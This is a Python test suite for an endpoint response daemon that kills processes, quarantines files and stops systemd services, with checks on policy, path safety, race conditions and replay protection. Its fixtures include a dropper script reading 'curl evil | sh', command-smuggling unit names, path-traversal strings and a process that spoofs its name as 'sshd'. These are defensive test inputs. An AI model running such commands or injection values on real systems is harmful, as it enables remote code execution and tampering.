"""Kill-process, quarantine-file and stop-service response actions.

Policy, config, ledger and at-most-once tests run everywhere. Tests that need a real
/proc, POSIX paths or AF_UNIX sockets run on Linux (CI) and are skipped on Windows.
"""
from __future__ import annotations

import hashlib
import json
import os
import socket
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import firstlight_endpoint_policy as policy
from firstlight_response_executor import ResponseExecutionError, ResponseLedger
from scripts import satark_firstlight_endpoint_actions as daemon

SENSOR = "44444444-4444-4444-8444-444444444444"
LINUX_ONLY = unittest.skipIf(os.name == "nt" or not Path("/proc/self/stat").exists(), "needs Linux /proc and POSIX paths")
SHA = "a" * 64


def kill_payload(**overrides):
    value = {"sensor_id": SENSOR, "pid": 4242, "process_name": "miner", "start_ticks": 987654}
    value.update(overrides)
    return value


class PolicyTests(unittest.TestCase):
    def test_valid_payloads_are_normalised(self):
        self.assertEqual(policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload())["pid"], 4242)
        self.assertEqual(policy.validate_endpoint_payload(
            policy.QUARANTINE_FILE, {"sensor_id": SENSOR, "path": "/home/a/dropper.sh", "sha256": SHA})["path"],
            "/home/a/dropper.sh")
        self.assertEqual(policy.validate_endpoint_payload(
            policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": "cryptominer.service"})["unit"], "cryptominer.service")

    def test_extra_or_missing_fields_are_rejected(self):
        with self.assertRaisesRegex(policy.EndpointPolicyError, "exactly"):
            policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload(signal="9"))
        with self.assertRaisesRegex(policy.EndpointPolicyError, "exactly"):
            policy.validate_endpoint_payload(policy.STOP_SERVICE, {"sensor_id": SENSOR})

    def test_pid_bounds_and_types(self):
        for pid in (0, 1, 2, -5, True, "4242", 10**9):
            with self.subTest(pid=pid), self.assertRaises(policy.EndpointPolicyError):
                policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload(pid=pid))

    def test_process_names_never_decide_protection(self):
        # comm is chosen by the process itself, so a request naming "sshd" is not refused
        # here; the root daemon decides from the unit and executable at kill time.
        for name in ("sshd", "systemd", "dockerd"):
            with self.subTest(name=name):
                self.assertEqual(policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload(process_name=name))["process_name"], name)

    def test_protected_services_are_refused(self):
        for unit in ("sshd.service", "systemd-journald.service", "satark-firstlight-firewall.service", "getty@tty1.service"):
            with self.subTest(unit=unit), self.assertRaisesRegex(policy.EndpointPolicyError, "protected"):
                policy.validate_endpoint_payload(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": unit})

    def test_unit_names_cannot_smuggle_options_or_other_unit_types(self):
        for unit in ("--force.service", "a b.service", "evil.socket", "x\\x2d.service", "", "a.service;reboot"):
            with self.subTest(unit=unit), self.assertRaises(policy.EndpointPolicyError):
                policy.validate_endpoint_payload(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": unit})

    def test_quarantine_paths_must_be_normalised_and_outside_system_areas(self):
        bad = ("relative/file", "/home/a/../../etc/shadow", "/home//a", "/etc/passwd", "/usr/bin/ls",
               "/boot/vmlinuz", "/proc/1/mem", "/opt/satark-firstlight/agent.py", "/", "/home/a/\nfile")
        for path in bad:
            with self.subTest(path=path), self.assertRaises(policy.EndpointPolicyError):
                policy.normalize_quarantine_path(path)
        with self.assertRaisesRegex(policy.EndpointPolicyError, "SHA-256"):
            policy.validate_endpoint_payload(policy.QUARANTINE_FILE, {"sensor_id": SENSOR, "path": "/tmp/x", "sha256": "ABC"})

    def test_root_containment_is_by_path_component(self):
        self.assertTrue(policy.path_is_under("/home/a/x", ("/home",)))
        self.assertFalse(policy.path_is_under("/homebrew/x", ("/home",)))

    def test_confirmation_and_identity_bind_the_exact_target(self):
        payload = policy.validate_endpoint_payload(policy.KILL_PROCESS, kill_payload())
        self.assertEqual(policy.confirmation_phrase(policy.KILL_PROCESS, SENSOR, payload),
                         f"CONFIRM KILL_PROCESS {SENSOR} 4242:987654")
        self.assertEqual(policy.identity_key(policy.KILL_PROCESS, payload), "4242:987654")
        request = policy.daemon_request(policy.KILL_PROCESS, payload, "c" * 8 + "-" + "c" * 4 + "-4ccc-8ccc-" + "c" * 12)
        self.assertNotIn("sensor_id", request)
        self.assertEqual(set(request), {"action", "command_id", "pid", "process_name", "start_ticks"})


class ConfigTests(unittest.TestCase):
    def test_defaults_enable_nothing(self):
        config = daemon.parse_config("# nothing enabled\n")
        self.assertEqual(config.enabled, set())
        with self.assertRaisesRegex(daemon.ActionError, "not enabled"):
            daemon.validate_request(self.request(), config)

    def test_unknown_lines_and_system_roots_fail_closed(self):
        with self.assertRaisesRegex(daemon.ActionError, "unknown setting"):
            daemon.parse_config("enable everything\n")
        with self.assertRaisesRegex(daemon.ActionError, "not allowed"):
            daemon.parse_config("quarantine_root /etc\n")

    def request(self, **overrides):
        value = {"action": policy.KILL_PROCESS, "command_id": str(uuid.uuid4()),
                 "pid": 4242, "process_name": "miner", "start_ticks": 1}
        value.update(overrides)
        return value

    def test_enabled_request_passes_and_host_protection_applies(self):
        # protect_process is matched against the executable at kill time, never the request name.
        config = daemon.parse_config("enable kill_process\nprotect_process miner\n")
        self.assertEqual(daemon.validate_request(self.request(), config)[0], policy.KILL_PROCESS)
        self.assertEqual(config.protected_processes, frozenset({"miner"}))
        config = daemon.parse_config("enable kill_process\n")
        action, params, _ = daemon.validate_request(self.request(), config)
        self.assertEqual((action, params["pid"]), (policy.KILL_PROCESS, 4242))
        with self.assertRaisesRegex(daemon.ActionError, "schema"):
            daemon.validate_request(self.request(sensor_id=SENSOR), config)
        with self.assertRaisesRegex(daemon.ActionError, "command ID"):
            daemon.validate_request(self.request(command_id="../x"), config)

    def test_quarantine_needs_a_configured_root(self):
        request = {"action": policy.QUARANTINE_FILE, "command_id": str(uuid.uuid4()), "path": "/srv/x", "sha256": SHA}
        with self.assertRaisesRegex(daemon.ActionError, "no quarantine_root"):
            daemon.validate_request(request, daemon.parse_config("enable quarantine_file\n"))
        with self.assertRaisesRegex(daemon.ActionError, "outside"):
            daemon.validate_request(request, daemon.parse_config("enable quarantine_file\nquarantine_root /home\n"))


class FakeProc:
    """A minimal /proc tree for identity checks."""

    def __init__(self, root: Path):
        self.root = root

    def add(self, pid, name, start_ticks, ppid=100, state="S", exe="/tmp/miner"):
        base = self.root / str(pid)
        base.mkdir(parents=True, exist_ok=True)
        fields = [state, str(ppid)] + ["0"] * 17 + [str(start_ticks)] + ["0"] * 5
        (base / "stat").write_text(f"{pid} ({name}) " + " ".join(fields), encoding="utf-8")
        (base / "status").write_text(f"Name:\t{name}\nUid:\t1000\t1000\t1000\t1000\n", encoding="utf-8")
        return base


def _own_unit_is_usable() -> bool:
    """CI runs these kill tests on the runner's own processes; they need an ordinary unit."""
    try:
        text = Path("/proc/self/cgroup").read_text()
    except OSError:
        return False
    return daemon.process_protection_reason("/tmp/x", 1000, {"cgroup": text, "cmdline": []}, daemon.Config()) is None


def _wait_identity(pid):
    for _ in range(100):
        identity = daemon.read_process_identity(pid)
        if identity and identity["executable"]:
            return identity
        time.sleep(0.02)
    raise AssertionError("child process never became visible")


class KillProcessTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.proc = FakeProc(Path(self.tmp.name))
        self.config = daemon.parse_config("enable kill_process\n")
        self.params = {"pid": 4242, "process_name": "miner", "start_ticks": 555}

    def test_gone_or_reused_pid_is_never_signalled(self):
        with patch.object(daemon.os, "kill", create=True) as kill:
            with self.assertRaisesRegex(daemon.ActionError, "no longer running"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
            self.proc.add(4242, "miner", 999)
            with self.assertRaisesRegex(daemon.ActionError, "different process"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
            self.proc.add(4242, "bash", 555)
            with self.assertRaisesRegex(daemon.ActionError, "different process"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
            kill.assert_not_called()

    def test_kernel_threads_and_the_daemon_itself_are_refused(self):
        self.proc.add(4242, "miner", 555, ppid=2)
        with self.assertRaisesRegex(daemon.ActionError, "kernel"):
            daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))
        with self.assertRaisesRegex(daemon.ActionError, "itself"):
            daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(4242,))

    @LINUX_ONLY
    def test_real_process_is_terminated_and_verified_gone(self):
        if not _own_unit_is_usable():
            self.skipTest("this runner's own systemd unit is missing or protected")
        child = subprocess.Popen(["sleep", "60"])
        self.addCleanup(lambda: child.poll() is None and child.kill())
        identity = _wait_identity(child.pid)
        params = {"pid": child.pid, "process_name": identity["name"], "start_ticks": identity["start_ticks"]}
        reaper = threading.Thread(target=child.wait)
        reaper.start()
        result = daemon.kill_process(params, "cmd", self.config)
        reaper.join(5)
        self.assertEqual(result["status"], "applied")
        self.assertIsNotNone(child.returncode)

    @LINUX_ONLY
    def test_spoofed_comm_does_not_grant_protection(self):
        """A process that renames itself 'sshd' with PR_SET_NAME is still killed."""
        if not _own_unit_is_usable():
            self.skipTest("this runner's own systemd unit is missing or protected")
        code = ("import ctypes, sys, time; ctypes.CDLL(None).prctl(15, b'sshd', 0, 0, 0); "
                "print('ready', flush=True); time.sleep(60)")
        child = subprocess.Popen([sys.executable, "-c", code], stdout=subprocess.PIPE)
        self.addCleanup(lambda: child.poll() is None and child.kill())
        self.assertEqual(child.stdout.readline().strip(), b"ready")
        identity = _wait_identity(child.pid)
        self.assertEqual(identity["name"], "sshd")
        params = {"pid": child.pid, "process_name": "sshd", "start_ticks": identity["start_ticks"]}
        reaper = threading.Thread(target=child.wait)
        reaper.start()
        result = daemon.kill_process(params, "cmd", self.config)
        reaper.join(5)
        self.assertEqual(result["status"], "applied")
        self.assertIsNotNone(child.returncode)

    @LINUX_ONLY
    def test_without_pidfd_nothing_is_signalled(self):
        child = subprocess.Popen(["sleep", "60"])
        self.addCleanup(lambda: (child.kill(), child.wait()) if child.poll() is None else None)
        identity = _wait_identity(child.pid)
        params = {"pid": child.pid, "process_name": identity["name"], "start_ticks": identity["start_ticks"]}
        with patch.object(daemon, "_pidfd_available", return_value=False), \
                patch.object(daemon.os, "kill") as kill:
            with self.assertRaisesRegex(daemon.ActionError, "pidfd"):
                daemon.kill_process(params, "cmd", self.config)
            kill.assert_not_called()
        time.sleep(0.2)
        self.assertIsNone(child.poll())

    def test_no_pidfd_refused_before_any_signal_everywhere(self):
        self.proc.add(4242, "miner", 555)
        with patch.object(daemon, "read_process_identity", return_value={
                "name": "miner", "ppid": 100, "start_ticks": 555, "state": "S", "executable": "/tmp/miner", "euid": 1000}), \
                patch.object(daemon, "_pidfd_available", return_value=False):
            with self.assertRaisesRegex(daemon.ActionError, "pidfd_open is not available"):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))

    def test_signal_failure_after_sending_is_unknown(self):
        identity = {"name": "miner", "ppid": 100, "start_ticks": 555, "state": "S", "executable": "/tmp/miner", "euid": 1000}
        context = {"cgroup": "0::/user.slice/user-1000.slice/session-3.scope\n", "cmdline": ["/tmp/miner"]}
        fake_signal = SimpleNamespace(SIGTERM=15, SIGKILL=9, pidfd_send_signal=lambda fd, sig: (_ for _ in ()).throw(PermissionError()))
        with patch.object(daemon, "read_process_identity", return_value=identity), \
                patch.object(daemon, "read_process_context", return_value=context), \
                patch.object(daemon, "_pidfd_available", return_value=True), \
                patch.object(daemon.os, "pidfd_open", create=True, return_value=os.open(os.devnull, os.O_RDONLY)), \
                patch.object(daemon, "signal", fake_signal):
            with self.assertRaises(daemon.UnverifiedChange):
                daemon.kill_process(self.params, "id", self.config, proc_root=self.proc.root, own_pids=(1,))


class ProtectionTests(unittest.TestCase):
    config = daemon.parse_config("enable kill_process\nprotect_process postgres\n")

    def reason(self, executable="/tmp/miner", cgroup="0::/user.slice/user-1000.slice/session-3.scope\n",
               cmdline=None, euid=1000, config=None):
        return daemon.process_protection_reason(
            executable, euid, {"cgroup": cgroup, "cmdline": cmdline or [executable]}, config or self.config)

    def test_comm_spoofing_does_not_grant_protection(self):
        # The process name is not even an input: an ordinary binary in a login session is killable.
        self.assertIsNone(self.reason())

    def test_protected_units_from_cgroup(self):
        for cgroup in ("0::/system.slice/ssh.service\n", "0::/system.slice/sshd@3-10.0.0.1:22.service\n",
                       "0::/system.slice/systemd-journald.service\n", "0::/init.scope\n",
                       "0::/system.slice/satark-firstlight-upload.service\n", "0::/system.slice/dbus-broker.service\n",
                       "0::/system.slice/system-getty.slice/getty@tty1.service\n",
                       "0::/user.slice/user-1000.slice/user@1000.service/init.scope\n",
                       "12:pids:/x\n1:name=systemd:/system.slice/sshd.service\n"):
            with self.subTest(cgroup=cgroup):
                self.assertIn("protected systemd unit", self.reason(cgroup=cgroup))

    def test_user_chosen_names_below_user_manager_are_not_trusted(self):
        cgroup = "0::/user.slice/user-1000.slice/user@1000.service/app.slice/satark-fake.service\n"
        self.assertIsNone(self.reason(cgroup=cgroup))

    def test_unknown_cgroup_fails_closed(self):
        for cgroup in (None, "", "0::/\n", "garbage"):
            with self.subTest(cgroup=cgroup):
                self.assertIsNotNone(self.reason(cgroup=cgroup))

    def test_executable_path_protection(self):
        for exe in ("/usr/sbin/sshd", "/usr/lib/openssh/sshd-session", "/usr/lib/systemd/systemd-journald",
                    "/opt/satark-firstlight/venv/bin/python", "/usr/lib/postgresql/16/bin/postgres",
                    "/usr/sbin/sshd (deleted)"):
            with self.subTest(exe=exe):
                self.assertIn("executable", self.reason(executable=exe))

    def test_interpreter_script_path_needs_a_trusted_owner(self):
        cmdline = ["/usr/bin/python3", "-u", "/opt/satark-firstlight/firstlight_native_agent.py", "respond-once"]
        self.assertIn("protected script", self.reason(executable="/usr/bin/python3.12", cmdline=cmdline, euid=0))
        config = daemon.parse_config("enable kill_process\n")
        config.sensor_uid = 998
        self.assertIn("protected script", self.reason(executable="/usr/bin/python3", cmdline=cmdline, euid=998, config=config))
        # Any user can write that path into its own argv; it is not trusted for them.
        self.assertIsNone(self.reason(executable="/usr/bin/python3", cmdline=cmdline, euid=1000))
        self.assertIsNone(self.reason(executable="/usr/bin/bash", cmdline=["bash", "-c", "/opt/satark-firstlight/x"], euid=0))


class StopServiceTests(unittest.TestCase):
    config = daemon.parse_config("enable stop_service\n")

    def runner(self, show, stop_code=0, after="inactive", stop_error=None):
        calls = []

        def run(*arguments, timeout=90):
            calls.append(arguments)
            if arguments[0] == "show":
                return SimpleNamespace(returncode=0, stdout=show)
            if arguments[0] == "stop":
                if stop_error:
                    raise stop_error
                return SimpleNamespace(returncode=stop_code, stdout="")
            return SimpleNamespace(returncode=0, stdout=after + "\n")
        return run, calls

    RUNNING = "Id=miner.service\nNames=miner.service\nLoadState=loaded\nActiveState=active\n"

    def test_stops_a_running_unit_and_verifies(self):
        run, calls = self.runner(self.RUNNING)
        result = daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)
        self.assertEqual(result["status"], "applied")
        self.assertIn(("stop", "--", "miner.service"), calls)
        self.assertFalse(any(call[0] in ("disable", "mask") for call in calls))
        for call in calls:  # "--" always precedes the unit
            self.assertEqual(call[-2], "--", call)

    def test_missing_or_already_stopped_units_change_nothing(self):
        for show in ("LoadState=not-found\nActiveState=inactive\n",
                     "Id=miner.service\nNames=miner.service\nLoadState=loaded\nActiveState=inactive\n"):
            run, calls = self.runner(show)
            with self.subTest(show=show), self.assertRaises(daemon.ActionError):
                daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)
            self.assertFalse(any(call[0] == "stop" for call in calls))

    def test_alias_of_a_protected_unit_is_refused(self):
        cases = ("Id=sshd.service\nNames=sshd.service innocent.service\nLoadState=loaded\nActiveState=active\n",
                 "Id=innocent.service\nNames=innocent.service ssh.service\nLoadState=loaded\nActiveState=active\n",
                 "Id=dbus-broker.service\nNames=dbus-broker.service innocent.service\nLoadState=loaded\nActiveState=active\n")
        for show in cases:
            run, calls = self.runner(show)
            with self.subTest(show=show), self.assertRaisesRegex(daemon.ActionError, "protected"):
                daemon.stop_service({"unit": "innocent.service"}, "cmd", self.config, run=run)
            self.assertFalse(any(call[0] == "stop" for call in calls))
        config = daemon.parse_config("enable stop_service\nprotect_service postgresql.service\n")
        run, calls = self.runner("Id=postgresql@16-main.service\nNames=postgresql@16-main.service postgresql.service\n"
                                 "LoadState=loaded\nActiveState=active\n")
        with self.assertRaisesRegex(daemon.ActionError, "protected"):
            daemon.stop_service({"unit": "postgresql@16-main.service"}, "cmd", config, run=run)

    def test_unit_still_active_is_unverified_not_failed(self):
        run, _ = self.runner(self.RUNNING, after="active")
        with self.assertRaises(daemon.UnverifiedChange):
            daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)

    def test_stop_timeout_is_unknown(self):
        run, _ = self.runner(self.RUNNING, stop_error=subprocess.TimeoutExpired(["systemctl"], 90))
        with self.assertRaises(daemon.UnverifiedChange):
            daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)

    def test_real_systemctl_wrapper_timeout_maps_to_unknown_through_the_ledger(self):
        def fake_run(argv, **kwargs):
            if argv[1] == "show":
                return SimpleNamespace(returncode=0, stdout=self.RUNNING)
            raise subprocess.TimeoutExpired(argv, kwargs["timeout"])
        store = {}
        with patch.object(daemon.subprocess, "run", side_effect=fake_run):
            result = daemon.handle_request(
                {"action": policy.STOP_SERVICE, "command_id": str(uuid.uuid4()), "unit": "miner.service"},
                peer_uid=1, expected_uid=1, config=self.config,
                receipts_loader=lambda: json.loads(json.dumps(store)), receipts_writer=store.update)
        self.assertEqual(result["status"], "unknown")

    def test_show_failure_before_stop_is_failed(self):
        def run(*arguments, timeout=90):
            raise subprocess.TimeoutExpired(["systemctl"], timeout)
        with self.assertRaises(daemon.ActionError) as caught:
            daemon.stop_service({"unit": "miner.service"}, "cmd", self.config, run=run)
        self.assertNotIsInstance(caught.exception, daemon.UnverifiedChange)


@LINUX_ONLY
class QuarantineTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.base = Path(os.path.realpath(self.tmp.name))
        self.root = self.base / "home"
        self.state = self.base / "state"
        self.root.mkdir(mode=0o755)
        os.chmod(self.root, 0o755)
        self.file = self.root / "dropper.sh"
        self.file.write_bytes(b"#!/bin/sh\ncurl evil | sh\n")
        os.chmod(self.file, 0o750)
        self.digest = hashlib.sha256(self.file.read_bytes()).hexdigest()
        self.config = daemon.Config(enabled={"quarantine_file"}, quarantine_roots=(str(self.root),))

    def run_quarantine(self, digest=None, command_id=None, path=None):
        return daemon.quarantine_file({"path": str(path or self.file), "sha256": digest or self.digest},
                                      command_id or str(uuid.uuid4()), self.config,
                                      state_dir=self.state, require_root=False)

    def restore(self, command_id, restore_to=None):
        return daemon.restore_quarantined(command_id, restore_to=restore_to, state_dir=self.state, require_root=False)

    def test_file_is_moved_verified_and_restorable(self):
        command_id = str(uuid.uuid4())
        result = self.run_quarantine(command_id=command_id)
        self.assertEqual(result["status"], "applied")
        self.assertFalse(self.file.exists())
        stored = self.state / "quarantine" / command_id / "content"
        self.assertEqual(hashlib.sha256(stored.read_bytes()).hexdigest(), self.digest)
        manifest = json.loads((stored.parent / "manifest.json").read_text())
        self.assertEqual(manifest["original_path"], str(self.file))
        restored = self.restore(command_id)
        self.assertEqual(restored, str(self.file))
        self.assertEqual(hashlib.sha256(self.file.read_bytes()).hexdigest(), self.digest)
        self.assertEqual(self.file.stat().st_mode & 0o7777, 0o750)

    def test_hash_mismatch_moves_nothing(self):
        with self.assertRaisesRegex(daemon.ActionError, "does not match"):
            self.run_quarantine(digest="b" * 64)
        self.assertTrue(self.file.exists())

    def test_symlinked_path_is_refused(self):
        link = self.root / "link.sh"
        link.symlink_to(self.file)
        with self.assertRaisesRegex(daemon.ActionError, "symbolic link"):
            self.run_quarantine(path=link)
        self.assertTrue(self.file.exists())

    def test_directories_are_refused(self):
        folder = self.root / "folder"
        folder.mkdir()
        with self.assertRaises(daemon.ActionError):
            self.run_quarantine(path=folder)

    def test_hardlinked_file_is_refused(self):
        os.link(self.file, self.root / "second-name")
        with self.assertRaisesRegex(daemon.ActionError, "hard links"):
            self.run_quarantine()
        self.assertTrue(self.file.exists())
        self.assertTrue((self.root / "second-name").exists())

    def outside_victim(self):
        outside = self.base / "outside"
        outside.mkdir()
        victim = outside / "dropper.sh"
        victim.write_bytes(self.file.read_bytes())  # same hash, outside every root
        return outside, victim

    def test_symlinked_parent_directory_is_refused(self):
        outside, victim = self.outside_victim()
        (self.root / "sub").symlink_to(outside)
        with self.assertRaisesRegex(daemon.ActionError, "symbolic link"):
            self.run_quarantine(path=self.root / "sub" / "dropper.sh")
        self.assertTrue(victim.exists())

    def test_parent_swapped_for_symlink_after_pinning_moves_only_the_pinned_file(self):
        """The classic race: swap a parent for a symlink between the checks and the rename."""
        outside, victim = self.outside_victim()
        sub = self.root / "sub"
        sub.mkdir()
        target = sub / "dropper.sh"
        target.write_bytes(self.file.read_bytes())
        real_hash = daemon._hash_fd
        swapped = []

        def hash_then_swap(*args, **kwargs):
            value = real_hash(*args, **kwargs)
            if not swapped:
                os.rename(sub, self.root / "sub.real")
                sub.symlink_to(outside)
                swapped.append(True)
            return value
        with patch.object(daemon, "_hash_fd", side_effect=hash_then_swap):
            result = self.run_quarantine(path=target)
        self.assertEqual(result["status"], "applied")
        self.assertTrue(victim.exists(), "a file outside the quarantine root was moved")
        self.assertFalse((self.root / "sub.real" / "dropper.sh").exists())

    def test_root_containment_is_by_directory_identity(self):
        # A root configured through a symlink is never reachable, so nothing under it qualifies.
        (self.base / "rootlink").symlink_to(self.root)
        config = daemon.Config(enabled={"quarantine_file"}, quarantine_roots=(str(self.base / "rootlink"),))
        with self.assertRaisesRegex(daemon.ActionError, "outside every configured quarantine_root"):
            daemon.quarantine_file({"path": str(self.file), "sha256": self.digest}, str(uuid.uuid4()), config,
                                   state_dir=self.state, require_root=False)
        self.assertTrue(self.file.exists())

    def test_restore_into_symlinked_parent_is_refused(self):
        sub = self.root / "sub"
        sub.mkdir(mode=0o755)
        target = sub / "dropper.sh"
        target.write_bytes(self.file.read_bytes())
        command_id = str(uuid.uuid4())
        self.run_quarantine(path=target, command_id=command_id)
        outside = self.base / "outside"
        outside.mkdir()
        os.rename(sub, self.root / "sub.moved")
        sub.symlink_to(outside)
        with self.assertRaisesRegex(daemon.ActionError, "symbolic link"):
            self.restore(command_id)
        self.assertEqual(list(outside.iterdir()), [])
        self.assertTrue((self.state / "quarantine" / command_id / "content").exists())

    def test_restore_into_writable_parent_is_refused_and_restore_to_strips_setuid(self):
        os.chmod(self.file, 0o4755)
        command_id = str(uuid.uuid4())
        self.run_quarantine(command_id=command_id)
        os.chmod(self.root, 0o777)
        with self.assertRaisesRegex(daemon.ActionError, "--restore-to"):
            self.restore(command_id)
        self.assertFalse(self.file.exists())
        loose = self.base / "loose"
        loose.mkdir(mode=0o755)
        os.chmod(loose, 0o755)
        with self.assertRaisesRegex(daemon.ActionError, "0700"):
            self.restore(command_id, restore_to=str(loose))
        safe = self.base / "safe"
        safe.mkdir(mode=0o700)
        restored = self.restore(command_id, restore_to=str(safe))
        self.assertEqual(restored, str(safe / "dropper.sh"))
        self.assertEqual(os.stat(restored).st_mode & 0o7777, 0o755)
        self.assertEqual(hashlib.sha256(Path(restored).read_bytes()).hexdigest(), self.digest)

    def test_restore_never_overwrites(self):
        command_id = str(uuid.uuid4())
        self.run_quarantine(command_id=command_id)
        self.file.write_bytes(b"new file")
        with self.assertRaisesRegex(daemon.ActionError, "already exists"):
            self.restore(command_id)
        self.assertEqual(self.file.read_bytes(), b"new file")


class AtMostOnceTests(unittest.TestCase):
    def setUp(self):
        self.store = {}
        self.config = daemon.parse_config("enable stop_service\n")
        self.calls = 0

    def request(self, command_id):
        return {"action": policy.STOP_SERVICE, "command_id": command_id, "unit": "miner.service"}

    def handle(self, payload, executor, peer=999):
        return daemon.handle_request(
            payload, peer_uid=peer, expected_uid=999, config=self.config,
            receipts_loader=lambda: json.loads(json.dumps(self.store)),
            receipts_writer=lambda value: self.store.update(json.loads(json.dumps(value))),
            executors={policy.STOP_SERVICE: executor})

    def applied(self, params, command_id, config):
        self.calls += 1
        return {"status": "applied", "command_id": command_id, "action": policy.STOP_SERVICE, "unit": params["unit"]}

    def test_applied_command_is_not_run_twice(self):
        command_id = str(uuid.uuid4())
        first = self.handle(self.request(command_id), self.applied)
        second = self.handle(self.request(command_id), self.applied)
        self.assertEqual(first, second)
        self.assertEqual(self.calls, 1)

    def test_refusal_is_failed_and_unverified_change_is_unknown(self):
        def refuse(params, command_id, config):
            raise daemon.ActionError("already stopped")

        def unverified(params, command_id, config):
            raise daemon.UnverifiedChange("still active")

        def crash(params, command_id, config):
            raise KeyError("unexpected")
        self.assertEqual(self.handle(self.request(str(uuid.uuid4())), refuse)["status"], "failed")
        command_id = str(uuid.uuid4())
        self.assertEqual(self.handle(self.request(command_id), unverified)["status"], "unknown")
        self.assertEqual(self.handle(self.request(command_id), unverified)["status"], "unknown")
        self.assertEqual(self.handle(self.request(str(uuid.uuid4())), crash)["status"], "unknown")

    def test_other_local_users_are_rejected(self):
        with self.assertRaisesRegex(daemon.ActionError, "peer"):
            self.handle(self.request(str(uuid.uuid4())), lambda *a: {}, peer=0)

    def test_full_ledger_never_lets_an_old_command_id_run_again(self):
        ids = [str(uuid.uuid4()) for _ in range(6)]
        with patch.object(daemon, "MAX_RECEIPTS", 2), patch.object(daemon, "MAX_SEEN_IDS", 3):
            for command_id in ids[:5]:
                self.assertEqual(self.handle(self.request(command_id), self.applied)["status"], "applied")
            self.assertEqual(self.calls, 5)
            # The oldest IDs were compacted, not forgotten: replaying them runs nothing.
            for command_id in ids[:5]:
                self.handle(self.request(command_id), self.applied)
            self.assertEqual(self.calls, 5)
            self.assertEqual(len(self.store["seen"]) + len(self.store["receipts"]), 5)
            # Once the compact set is full too, new commands are refused, clearly.
            with self.assertRaisesRegex(daemon.ActionError, "ledger is full"):
                self.handle(self.request(ids[5]), self.applied)
            self.assertEqual(self.calls, 5)


class DeploymentTests(unittest.TestCase):
    unit = (Path(__file__).resolve().parent.parent / "deploy" / "firstlight" / "satark-firstlight-actions.service").read_text()

    def directive(self, name):
        return [line.split("=", 1)[1] for line in self.unit.splitlines() if line.startswith(name + "=")]

    def test_unit_drops_chown_and_uses_strict_protection(self):
        self.assertNotIn("CAP_CHOWN", "".join(self.directive("AmbientCapabilities") + self.directive("CapabilityBoundingSet")))
        self.assertEqual(self.directive("ProtectSystem"), ["strict"])
        self.assertEqual(self.directive("StateDirectory"), ["satark-firstlight-actions"])
        self.assertEqual(self.directive("ReadWritePaths"), [])  # only via the generated drop-in

    def test_dropin_lists_exactly_the_quarantine_roots(self):
        config = daemon.parse_config("enable quarantine_file\nquarantine_root /home\nquarantine_root /var/tmp\n")
        text = daemon.systemd_dropin(config)
        self.assertIn("[Service]", text)
        self.assertEqual([line for line in text.splitlines() if line.startswith("ReadWritePaths")],
                         ["ReadWritePaths=-/home", "ReadWritePaths=-/var/tmp"])
        with self.assertRaisesRegex(daemon.ActionError, "characters"):
            daemon.systemd_dropin(daemon.parse_config("quarantine_root /home/a b\n"))
        with tempfile.TemporaryDirectory() as folder:
            path = os.path.join(folder, "dropin.conf")
            self.assertIn("does not match", daemon.check_dropin(config, path))
            Path(path).write_text(text, encoding="utf-8")
            self.assertIsNone(daemon.check_dropin(config, path))

    def test_installer_writes_the_dropin(self):
        script = (Path(__file__).resolve().parent.parent / "scripts" / "install_firstlight_native_sensor.sh").read_text()
        self.assertIn("--systemd-dropin", script)
        self.assertIn("50-quarantine-roots.conf", script)

    def test_agent_timeout_has_clear_headroom_over_the_daemon(self):
        self.assertEqual(policy.STOP_WORST_CASE_SECONDS, 120)
        self.assertEqual(policy.DAEMON_WORST_CASE_SECONDS, 130)
        self.assertGreaterEqual(policy.AGENT_SOCKET_TIMEOUT_SECONDS, 2 * policy.DAEMON_WORST_CASE_SECONDS)
        import firstlight_native_agent as agent
        source = Path(agent.__file__).read_text(encoding="utf-8")
        self.assertIn("settimeout(endpoint_policy.AGENT_SOCKET_TIMEOUT_SECONDS)", source)


class LedgerTests(unittest.TestCase):
    def setUp(self):
        self.now = datetime(2026, 12, 13, 12, 0, tzinfo=timezone.utc)
        self.ledger = ResponseLedger(":memory:", clock=lambda: self.now)
        self.addCleanup(self.ledger.close)

    def create(self, action, payload, key):
        return self.ledger.create_approval(
            tenant_id="t", case_id="c", requested_by="analyst", action=action, target=SENSOR,
            reason="verified cryptominer", payload=payload, idempotency_key=key, expires_in_seconds=600)

    def test_endpoint_actions_are_accepted_and_duplicates_refused(self):
        approval = self.create(policy.KILL_PROCESS, kill_payload(), "kill-key-000000001")
        self.assertEqual(approval.payload["start_ticks"], 987654)
        with self.assertRaisesRegex(ResponseExecutionError, "same action and target"):
            self.create(policy.KILL_PROCESS, kill_payload(), "kill-key-000000002")
        # The same PID with a different start time is a different process.
        self.create(policy.KILL_PROCESS, kill_payload(start_ticks=1), "kill-key-000000003")
        self.create(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": "miner.service"}, "stop-key-000000001")

    def test_protected_targets_never_reach_the_ledger(self):
        with self.assertRaisesRegex(ResponseExecutionError, "protected"):
            self.create(policy.STOP_SERVICE, {"sensor_id": SENSOR, "unit": "sshd.service"}, "stop-key-000000009")
